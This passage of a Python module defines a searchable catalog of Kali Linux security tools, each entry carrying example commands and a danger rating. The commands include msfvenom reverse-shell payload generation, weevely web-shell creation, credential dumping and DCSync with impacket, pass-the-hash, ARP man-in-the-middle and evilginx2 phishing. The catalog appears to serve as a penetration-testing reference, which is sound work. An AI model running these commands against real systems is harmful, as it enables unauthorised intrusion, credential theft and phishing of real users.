              [{"desc":"Run","cmd":"./lse.sh"}],"linux-exploit-suggester",kali_only=True,tags=["kernel","exploit","linux","pe"]),
    # Exploitation
    LinuxTool("beef-xss","exploitation","Browser Exploitation Framework","beef-xss",[],
              [{"desc":"Start server","cmd":"beef-xss &"}],"beef-xss",kali_only=True,tags=["xss","browser","exploit","social"],danger_level="dangerous"),
    LinuxTool("searchsploit","exploitation","Search exploit-db from CLI","searchsploit",
              ["-u","--cve","--id","-m","-x","-p"],
              [{"desc":"Search Apache","cmd":"searchsploit apache 2.4"},
               {"desc":"Mirror exploit","cmd":"searchsploit -m 12345"}],"exploitdb",kali_only=True,tags=["exploit","database","cve","search"]),
    LinuxTool("weevely","webshell","PHP web shell generator and manager","weevely",
              ["generate","terminal"],
              [{"desc":"Generate shell","cmd":"weevely generate password shell.php"},
               {"desc":"Connect to shell","cmd":"weevely http://target.com/shell.php password"}],"weevely",kali_only=True,tags=["webshell","php","backdoor"],danger_level="dangerous"),
    LinuxTool("msfvenom","payload_gen","Generate Metasploit payloads","msfvenom",
              ["-p","-f","-e","-i","-o","--platform","--arch","LHOST","LPORT"],
              [{"desc":"Windows reverse shell","cmd":"msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=IP LPORT=4444 -f exe -o shell.exe"},
               {"desc":"Linux ELF","cmd":"msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=IP LPORT=4444 -f elf -o shell"}],"metasploit-framework",kali_only=True,tags=["payload","shellcode","exploit"],danger_level="dangerous"),
    # Post Exploitation
    LinuxTool("empire","post_exploitation","PowerShell/Python post-exploitation agent","powershell-empire",[],
              [{"desc":"Start server","cmd":"cd /opt/Empire && ./empire --rest"}],"powershell-empire",kali_only=True,tags=["powershell","agent","post-exploitation","windows"],danger_level="dangerous"),
    LinuxTool("evil-winrm","post_exploitation","WinRM shell for hacking","evil-winrm",
              ["-i","-u","-p","-H","-s","-e"],
              [{"desc":"Connect with password","cmd":"evil-winrm -i target -u admin -p password"},
               {"desc":"With hash","cmd":"evil-winrm -i target -u admin -H NTLM_HASH"}],"evil-winrm",kali_only=True,tags=["winrm","windows","shell"],danger_level="dangerous"),
    LinuxTool("crackmapexec","lateral_movement","SMB/WMI/SSH Swiss army knife","crackmapexec",
              ["smb","winrm","ssh","mssql","-u","-p","-H","--shares","--sam","--ntds"],
              [{"desc":"Enumerate shares","cmd":"crackmapexec smb target -u user -p pass --shares"},
               {"desc":"Pass-the-hash","cmd":"crackmapexec smb 10.0.0.0/24 -u admin -H HASH"}],"crackmapexec",kali_only=True,tags=["smb","windows","lateral","hash"],danger_level="dangerous"),
    LinuxTool("impacket-secretsdump","credential_dump","Extract credentials from Windows","impacket-secretsdump",
              ["-just-dc","-just-dc-user","-ntds"],
              [{"desc":"Remote dump","cmd":"impacket-secretsdump user:pass@target"},
               {"desc":"DCSync","cmd":"impacket-secretsdump -just-dc domain/admin:pass@DC"}],"impacket-scripts",kali_only=True,tags=["credential","ntds","dcsync","windows"],danger_level="dangerous"),
    LinuxTool("bloodhound","active_directory","AD attack path analysis","bloodhound",[],
              [{"desc":"Start neo4j + bloodhound","cmd":"neo4j start && bloodhound &"}],"bloodhound",kali_only=True,tags=["active-directory","graph","privilege-escalation","enum"]),
    LinuxTool("sharphound","active_directory","BloodHound data collector","SharpHound.exe",
              ["--CollectionMethods","All","-d","--ZipFileName"],
              [{"desc":"Collect all data","cmd":"SharpHound.exe --CollectionMethods All -d domain.local"}],"bloodhound",kali_only=True,tags=["active-directory","collector","enum"]),
    # Password Attacks
    LinuxTool("crunch","wordlist_gen","Wordlist generator","crunch",
              ["min","max","charset","-t","-o","-p"],
              [{"desc":"Generate 8-char alpha","cmd":"crunch 8 8 abcdefghijklmnopqrstuvwxyz -o wordlist.txt"},
               {"desc":"Pattern based","cmd":"crunch 10 10 -t admin@@@@ -o list.txt"}],"crunch",kali_only=True,tags=["wordlist","generate","password"]),
    LinuxTool("cewl","wordlist_gen","Scrape wordlist from website","cewl",
              ["-d","-m","-w","--with-numbers","-e"],
              [{"desc":"Depth 3, min 6 chars","cmd":"cewl -d 3 -m 6 -w wordlist.txt http://target.com"}],"cewl",kali_only=True,tags=["wordlist","scrape","custom"]),
    LinuxTool("hashid","hash_analysis","Identify hash types","hashid",["-m","-j","-e"],
              [{"desc":"Identify hash","cmd":"hashid 5f4dcc3b5aa765d61d8327deb882cf99"}],"hashid",tags=["hash","identify","password"]),
    LinuxTool("hash-identifier","hash_analysis","Identify hash algorithm","hash-identifier",[],
              [{"desc":"Interactive","cmd":"hash-identifier"}],"hash-identifier",kali_only=True,tags=["hash","identify"]),
    # Wireless
    LinuxTool("wifite2","wireless","Automated wireless auditing","wifite",["-i","--kill","--wpa","--wep"],
              [{"desc":"Auto attack","cmd":"wifite --kill"}],"wifite",kali_only=True,tags=["wireless","wifi","automated","crack"],danger_level="dangerous"),
    LinuxTool("reaver","wireless","WPS brute-force attack tool","reaver",
              ["-i","-b","-c","-vv","--no-nacks"],
              [{"desc":"WPS attack","cmd":"reaver -i wlan0mon -b BSSID -c 6 -vv"}],"reaver",kali_only=True,tags=["wps","wifi","brute-force"],danger_level="dangerous"),
    LinuxTool("fern-wifi-cracker","wireless","Wireless security auditing GUI","fern-wifi-cracker",[],
              [{"desc":"Launch","cmd":"fern-wifi-cracker &"}],"fern-wifi-cracker",kali_only=True,tags=["wireless","gui","audit"]),
    # Web Application
    LinuxTool("dirb","web_fuzzing","Web content scanner","dirb",
              ["url","wordlist","-o","-a","-r","-z"],
              [{"desc":"Basic scan","cmd":"dirb http://target.com /usr/share/dirb/wordlists/common.txt"}],"dirb",kali_only=True,tags=["web","directory","fuzz"]),
    LinuxTool("whatweb","web_recon","Web fingerprinting","whatweb",
              ["-v","-a","--log-json","--aggression"],
              [{"desc":"Fingerprint site","cmd":"whatweb -v -a 3 http://target.com"}],"whatweb",kali_only=True,tags=["web","fingerprint","recon"]),
    LinuxTool("wafw00f","waf_detection","Detect Web Application Firewalls","wafw00f",
              ["-a","-v","-l"],
              [{"desc":"Detect WAF","cmd":"wafw00f http://target.com"}],"wafw00f",kali_only=True,tags=["waf","detect","web","recon"]),
    LinuxTool("commix","command_injection","Command injection testing tool","commix",
              ["--url","--data","--cookie","--chunk","--file-write"],
              [{"desc":"Test GET param","cmd":"commix --url='http://target.com/?cmd=id'"}],"commix",kali_only=True,tags=["command-injection","web","exploitation"]),
    # Sniffing / Spoofing
    LinuxTool("ettercap","sniffing","Sniffing and MITM attacks","ettercap",["-T","-q","-M","arp:remote","-G"],
              [{"desc":"ARP MITM","cmd":"ettercap -T -q -M arp:remote /victim// /gateway//"},
               {"desc":"GUI mode","cmd":"ettercap -G &"}],"ettercap",kali_only=True,tags=["mitm","arp","sniff","credential"],danger_level="dangerous"),
    LinuxTool("dsniff","sniffing","Password sniffing tools","dsniff",["-i","-p"],
              [{"desc":"Start sniff","cmd":"dsniff -i eth0"}],"dsniff",kali_only=True,tags=["sniff","password","credential"],danger_level="dangerous"),
    LinuxTool("sslstrip","mitm","Strip HTTPS to HTTP","sslstrip",["-l","-w","-k"],
              [{"desc":"Start on 10000","cmd":"sslstrip -l 10000"}],"sslstrip",kali_only=True,tags=["ssl","strip","mitm","https"],danger_level="dangerous"),
    # Reverse Engineering
    LinuxTool("ltrace","reverse_engineering","Library call tracer","ltrace",["-p","-l","-S"],
              [{"desc":"Trace binary","cmd":"ltrace ./binary"}],"ltrace",tags=["trace","library","re"]),
    LinuxTool("apktool","mobile","Decompile/recompile Android APKs","apktool",
              ["d","b","if","-o"],
              [{"desc":"Decompile","cmd":"apktool d app.apk -o output/"},
               {"desc":"Rebuild","cmd":"apktool b output/ -o patched.apk"}],"apktool",tags=["android","apk","reverse","mobile"]),
    LinuxTool("jadx","mobile","Dex to Java decompiler","jadx",["-d","--show-bad-code","--export-gradle"],
              [{"desc":"Decompile APK","cmd":"jadx -d output app.apk"}],"jadx",tags=["android","java","decompile","mobile"]),
    # Social Engineering
    LinuxTool("setoolkit","social_engineering","Social-Engineer Toolkit","setoolkit",[],
              [{"desc":"Launch SET","cmd":"setoolkit"}],"set",kali_only=True,tags=["social-engineering","phishing","exploits"],danger_level="dangerous"),
    LinuxTool("gophish","phishing","Phishing campaign management","gophish",[],
              [{"desc":"Start server","cmd":"./gophish"}],"gophish",kali_only=True,tags=["phishing","campaign","social"],danger_level="dangerous"),
    LinuxTool("evilginx2","phishing","Reverse proxy phishing framework","evilginx2",["-p","-debug"],
              [{"desc":"Start","cmd":"evilginx2 -p /usr/share/evilginx/phishlets"}],"evilginx2",kali_only=True,tags=["phishing","mitm","2fa-bypass"],danger_level="dangerous"),
    # Cloud / Container
    LinuxTool("pacu","cloud","AWS exploitation framework","pacu",[],
              [{"desc":"Start pacu","cmd":"python3 pacu.py"}],"pacu",kali_only=True,tags=["aws","cloud","exploitation","iam"]),
    LinuxTool("cloud_enum","cloud","Multi-cloud enumeration tool","cloud_enum",
              ["-k","--azure","--aws","--gcp"],
              [{"desc":"Enumerate all clouds","cmd":"cloud_enum -k companyname"}],"cloud-enum",kali_only=True,tags=["cloud","enum","aws","azure","gcp"]),
    LinuxTool("trivy","cloud","Container vulnerability scanner","trivy",
              ["image","fs","repo","--severity","--format"],
              [{"desc":"Scan image","cmd":"trivy image nginx:latest"},{"desc":"Scan filesystem","cmd":"trivy fs /path/to/code"}],"trivy",tags=["container","docker","security","scan"]),
    LinuxTool("docker","containers","Container platform CLI","docker",
              ["run","exec","ps","images","pull","build","network","inspect","volume","stats"],
              [{"desc":"Run container","cmd":"docker run -it ubuntu bash"},
               {"desc":"Check caps","cmd":"docker inspect <container> | jq '.[0].HostConfig.CapAdd'"}],"docker",tags=["container","docker","deploy"]),
    LinuxTool("kubectl","kubernetes","Kubernetes CLI","kubectl",
              ["get","describe","exec","apply","delete","logs","port-forward","auth"],
              [{"desc":"Get pods","cmd":"kubectl get pods -A"},{"desc":"Exec shell","cmd":"kubectl exec -it pod -- /bin/bash"}],"kubectl",tags=["kubernetes","k8s","containers","cloud"]),
    # Misc / CTF
    LinuxTool("pwncat","ctf","Post-exploitation and reverse shell handler","pwncat",["-l","-p","--ssl"],
              [{"desc":"Listen","cmd":"pwncat -lp 4444"}],"pwncat-cs",kali_only=True,tags=["reverse-shell","post-exploitation","ctf"],danger_level="caution"),
    LinuxTool("cyberchef","ctf","Data manipulation swiss army knife","cyberchef",[],
              [{"desc":"Open web UI","cmd":"python3 -m http.server 8080  # serve cyberchef"}],"cyberchef",tags=["encode","decode","transform","ctf"]),
    LinuxTool("checksec","exploit_dev","Security properties of binaries","checksec",
              ["--file","--json","--all"],
              [{"desc":"Check binary protections","cmd":"checksec --file=./binary"},
               {"desc":"All binaries","cmd":"checksec --all"}],"checksec",tags=["exploit","binary","protections","nx","pie"]),
    LinuxTool("patchelf","exploit_dev","Modify ELF files","patchelf",
              ["--set-rpath","--replace-needed","--set-interpreter"],
              [{"desc":"Set rpath","cmd":"patchelf --set-rpath /path/to/libs binary"}],"patchelf",tags=["elf","binary","patchelf","libc"]),
    LinuxTool("one_gadget","exploit_dev","Find one-gadget RCE in libc","one_gadget",["-b","-l"],
              [{"desc":"Find gadgets","cmd":"one_gadget /lib/x86_64-linux-gnu/libc.so.6"}],"one-gadget",kali_only=True,tags=["rop","libc","gadget","exploit"]),
    LinuxTool("seccomp-tools","exploit_dev","Analyse seccomp filters","seccomp-tools",
              ["dump","disasm","emu"],
              [{"desc":"Dump filter","cmd":"seccomp-tools dump ./binary"}],"seccomp-tools",tags=["seccomp","sandbox","exploit","syscall"]),
    LinuxTool("ghidra-headless","reverse_engineering","Ghidra headless analyser","ghidra_headless",
              ["-import","-postScript","-scriptPath"],
              [{"desc":"Auto-analyse","cmd":"ghidra_headless /tmp/project proj -import binary -postScript PrintASM.java"}],"ghidra",tags=["re","decompile","headless","script"]),
    LinuxTool("peda","debugging","Python Exploit Development Assistance for GDB","gdb (with peda)",[],
              [{"desc":"Use peda comands","cmd":"# In gdb: checksec, aslr, ropgadget, shellcode"}],"peda",tags=["gdb","exploit","debug","peda"]),
]

# ─────────────────────────────────────────────────────────────────
# Master catalog
# ─────────────────────────────────────────────────────────────────
ALL_LINUX_TOOLS: List[LinuxTool] = SECTION_A + SECTION_B + SECTION_C

_BY_NAME:     Dict[str, LinuxTool] = {t.name: t for t in ALL_LINUX_TOOLS}
_BY_CATEGORY: Dict[str, List[LinuxTool]] = {}
for _t in ALL_LINUX_TOOLS:
    _BY_CATEGORY.setdefault(_t.category, []).append(_t)


class LinuxToolCatalog:
    """Query interface for the Linux/Kali tool catalog."""

    # ----------------------------------------------------------------
    def get(self, name: str) -> Optional[LinuxTool]:
        return _BY_NAME.get(name)

    def list_categories(self) -> List[str]:
        return sorted(_BY_CATEGORY.keys())

    def by_category(self, category: str) -> List[LinuxTool]:
        return _BY_CATEGORY.get(category, [])

    def kali_only(self) -> List[LinuxTool]:
        return [t for t in ALL_LINUX_TOOLS if t.kali_only]

    def safe_tools(self) -> List[LinuxTool]:
        return [t for t in ALL_LINUX_TOOLS if t.danger_level == "safe"]

    def dangerous_tools(self) -> List[LinuxTool]:
        return [t for t in ALL_LINUX_TOOLS if t.danger_level == "dangerous"]

    def search(self, query: str, limit: int = 20) -> List[LinuxTool]:
        q = query.lower()
        exact = [t for t in ALL_LINUX_TOOLS if q == t.name.lower()]
        if exact:
            return exact
        results = []
        for t in ALL_LINUX_TOOLS:
            score = (
                (4 if q in t.name.lower() else 0) +
                (3 if q in t.description.lower() else 0) +
                (2 if q in t.category.lower() else 0) +
                (1 if any(q in tag for tag in t.tags) else 0)
            )
            if score:
                results.append((score, t))
        results.sort(key=lambda x: x[0], reverse=True)
        return [t for _, t in results[:limit]]

    def recommend_for_task(self, task_description: str, max_results: int = 10) -> List[LinuxTool]:
        """Score tools against a natural-language task description."""
        words = set(task_description.lower().split())
        scored = []
        for t in ALL_LINUX_TOOLS:
            desc_words = set(t.description.lower().split())
            tag_words  = set(w for tag in t.tags for w in tag.split("-"))
            cat_words  = set(t.category.lower().split("_"))
            overlap = len(words & (desc_words | tag_words | cat_words))
            if overlap:
                scored.append((overlap, t))
        scored.sort(key=lambda x: x[0], reverse=True)
        return [t for _, t in scored[:max_results]]

    def get_usage_example(self, name: str) -> Optional[Dict[str, Any]]:
        t = self.get(name)
        if not t:
            return None
        return {
            "name": t.name,
            "command": t.command,
            "common_flags": t.common_flags,
            "examples": t.examples,
        }

    def stats(self) -> Dict[str, Any]:
        return {
            "total": len(ALL_LINUX_TOOLS),
            "kali_only": sum(1 for t in ALL_LINUX_TOOLS if t.kali_only),
            "safe": sum(1 for t in ALL_LINUX_TOOLS if t.danger_level == "safe"),
            "caution": sum(1 for t in ALL_LINUX_TOOLS if t.danger_level == "caution"),
            "dangerous": sum(1 for t in ALL_LINUX_TOOLS if t.danger_level == "dangerous"),
            "categories": len(_BY_CATEGORY),
            "section_a": len(SECTION_A),
            "section_b": len(SECTION_B),
            "section_c": len(SECTION_C),
        }

    def export_json(self, path: str = "/tmp/linux_catalog.json") -> str:
        with open(path, "w") as f:
            json.dump([t.to_dict() for t in ALL_LINUX_TOOLS], f, indent=2)
        return path

    def export_markdown(self, path: str = "/tmp/linux_catalog.md") -> str:
        lines = ["# Linux + Kali Tool Catalog\n"]
        for cat, tools in sorted(_BY_CATEGORY.items()):
            lines.append(f"\n## {cat.replace('_',' ').title()}\n")
            lines.append("| Tool | Description | Danger | Kali? |")
            lines.append("|---|---|---|---|")
            for t in tools:
                kali = "✅" if t.kali_only else ""
                lines.append(f"| `{t.name}` | {t.description} | {t.danger_level} | {kali} |")
        with open(path, "w") as f:
            f.write("\n".join(lines))
        return path


# Default instance
catalog = LinuxToolCatalog()
